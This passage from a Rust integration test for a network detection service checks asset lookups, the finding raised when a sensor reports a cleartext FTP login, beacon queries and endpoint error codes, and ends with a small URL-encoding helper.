    assert_eq!(one.body["asset"]["services"][0], "tcp/8080", "{}", one.body);
    assert!(!one.body["conns"].as_array().unwrap().is_empty());
    assert_eq!(
        s.call(Method::GET, "/api/network/assets/nope", None)
            .await
            .status,
        StatusCode::NOT_FOUND
    );

    // A cleartext login from the sensor becomes a network finding.
    let r = s
        .ingest(
            TOKEN,
            json!({"host": "sensor1", "kind": "ndr.notice", "src_ip": "10.0.0.5", "dst_ip": "10.0.0.9", "user": "alice",
                   "message": "cleartext credentials", "fields": {"notice.name": "cleartext-credentials", "credential.protocol": "ftp"}}),
        )
        .await;
    assert_eq!(r.status, StatusCode::OK);
    let found = s
        .until("the cleartext finding", || async {
            let r = s.call(Method::GET, "/api/network/findings", None).await;
            r.body
                .as_array()?
                .iter()
                .find(|a| a["rule_id"] == "ndr.cleartext-credentials")
                .cloned()
        })
        .await;
    assert!(found["summary"].as_str().unwrap().contains("alice"));

    let b = s
        .call(Method::GET, "/api/network/beacons?min_score=0", None)
        .await;
    assert_eq!(b.status, StatusCode::OK);
    assert!(b.body.is_array());
    // No agent sensor module saw the flow (the sensor above posts through ingest).
    let p = s.call(Method::GET, "/api/network/pcap?id=x", None).await;
    assert_eq!(p.status, StatusCode::NOT_FOUND, "{}", p.body);
    let bad = s.call(Method::GET, "/api/network/flow", None).await;
    assert_eq!(bad.status, StatusCode::BAD_REQUEST);

    let bg = s.bg.take().unwrap();
    bg.shutdown(&s.app).await;
}

fn urlencode(s: &str) -> String {
    s.bytes()
        .map(|b| match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' => (b as char).to_string(),
            _ => format!("%{b:02X}"),
        })
        .collect()
}
